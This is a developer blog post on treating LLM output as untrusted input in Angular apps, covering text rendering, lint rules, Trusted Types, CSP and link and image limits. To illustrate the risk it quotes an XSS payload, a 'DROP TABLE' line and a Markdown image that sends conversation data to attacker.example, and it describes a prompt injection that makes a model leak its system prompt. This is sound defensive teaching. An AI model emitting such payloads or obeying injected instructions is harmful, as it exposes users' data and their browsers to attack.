---
status: "active"
title: "Model output is untrusted input — rendering LLM answers safely in the browser"
description: Why a schema-valid model answer can still carry HTML, links and images that attack your users, and how text rendering, Angular's sanitizer, lint rules, Trusted Types and CSP keep it inert.
layout: post
author: Wilson Mendes
date: '2026-12-16T09:00:00.000Z'
path: /posts/model-output-is-untrusted-input-rendering-llm-answers-safely/
category: "post"
lang: en
tags: ['ai', 'security', 'frontend', 'angular', 'javascript']
---

![](./hero.jpg)

> TL;DR; Treat every model answer like a comment from an anonymous user: render it as text, never as HTML, and let the browser enforce that with lint rules, Trusted Types and a strict CSP. A valid schema tells you the shape of the answer, not its intent 🎉

This is the third post in a short series on securing AI features. The first two cover the [workshop](/posts/secure-ai-features-in-modern-web-apps-workshop-recap/) and [how to test the controls](/posts/testing-ai-features-without-testing-the-model/).

### Introduction

We spend a lot of energy on what goes **into** the model: system prompts, delimiters, input limits. Then the answer comes back and goes straight into the page, because it came from "our" backend.

That answer was shaped by whatever the user, a web page or a document put into the context. If an injection works, the attacker writes part of your HTML.

In this post we'll see why schema validation is not enough on its own, and the layers I use in the browser so that model text stays text.

### A valid answer can still be an attack

My workshop repo has a mock scenario called `injection-echo`. When the question tries an injection, the fake model "obeys": the summary leaks the system prompt and ends with `<img src=x onerror=alert('xss')>`, and the recommendations say `Run: DROP TABLE customers;`.

Here is the uncomfortable part. **That answer passes the Insight schema.** The summary is a string under 2,000 characters, the risk level is `low`, and there are two recommendations. Zod is happy.

> A valid schema says nothing about intent.

So the API validates the shape, and the UI must still treat every string inside it as hostile.

### Layer 1 — render text, not HTML

In Angular, interpolation is the safe default. `{{ result.summary }}` becomes a text node, so the payload shows up as literal characters on the screen and nothing runs.

```html
<!-- Validated by the API, still untrusted text: interpolation only (Angular escapes it). -->
<p class="summary">{{ result.summary }}</p>
<ul>
  @for (item of result.recommendations; track $index) {
  <li>{{ item }}</li>
  }
</ul>
```

This is the template from the workshop. Structured output helps here too: when the model returns fields instead of a blob of Markdown, your components decide the markup, and the model only fills text slots.

### Layer 2 — make the unsafe path fail in lint

`[innerHTML]` with Angular's sanitizer removes scripts and event handlers, but it still keeps links, images and formatting. And `bypassSecurityTrustHtml()` removes the sanitizer entirely. A rule beats a code review comment, so the workshop repo bans both:

```js
// apps/web/**/*.ts
{
  selector: 'CallExpression[callee.property.name=/^bypassSecurityTrust/]',
  message: 'Do not bypass Angular sanitization. Render model output as text.',
},

// apps/web/**/*.html
{
  selector: 'BoundAttribute[name="innerHTML"]',
  message: 'Do not bind [innerHTML]. Render model output as text with {{ }}.',
},
```

Both live in `no-restricted-syntax`, next to `no-eval` and `no-new-func`. If your product really needs rich answers, render Markdown into a small allowlist of elements (paragraphs, lists, code, emphasis) and sanitize the result, for example with DOMPurify, before it touches the DOM.

### Layer 3 — Trusted Types and a strict CSP

Lint covers your code. Trusted Types cover everything else that runs on the page, including third-party code. With this CSP directive, the browser refuses to assign a plain string to sinks like `innerHTML`:

```
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types angular angular#bundler
```

Angular supports this out of the box: its sanitizer creates values through a policy called `angular` (and `angular#bundler` covers lazy-loaded chunks), so the app keeps working, and any other string that reaches an HTML sink throws instead of executing. Add `script-src 'self'` with no `'unsafe-inline'`, and an injected `onerror` handler has nowhere to run.

### Layer 4 — watch the images and the links

Here is an attack that needs no JavaScript at all. An injected instruction asks the model to add a Markdown image, and the URL carries data from the conversation:

```md
![chart](https://attacker.example/pixel.png?d=<data from the conversation>)
```

If your UI renders Markdown images, the browser fetches that URL the moment the answer appears. Nobody clicks anything, and the data has already left.

Three cheap defences:

1. Do not render images from model output at all, or only from your own origin.
2. Set `img-src` in your CSP to the origins you actually use. The request is blocked even if the markup gets through.
3. For links, allow only `https:` URLs, add `rel="noopener noreferrer"`, and show the full domain. Angular already neutralises `javascript:` URLs in bindings.

### Layer 5 — headers on the API

The workshop API sends `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer` and `X-Frame-Options: DENY`, plus `Cache-Control: no-store` on `/api`. Responses are JSON, so the HTML payload only ever comes back as JSON text, never as `text/html`, and there is a test for exactly that.

### That’s all for now

None of these layers is new. They are the same rules we apply to user comments, and that is the point: **the model is one more user you do not control.** Give its words the same treatment and most of these attacks have nowhere to go.

I hope you enjoyed this reading as much as I enjoyed writing it. Thank you so much for reading until the end and see you soon!

🚀🚀🚀🚀🚀🚀

<hr />

### Cya 👋
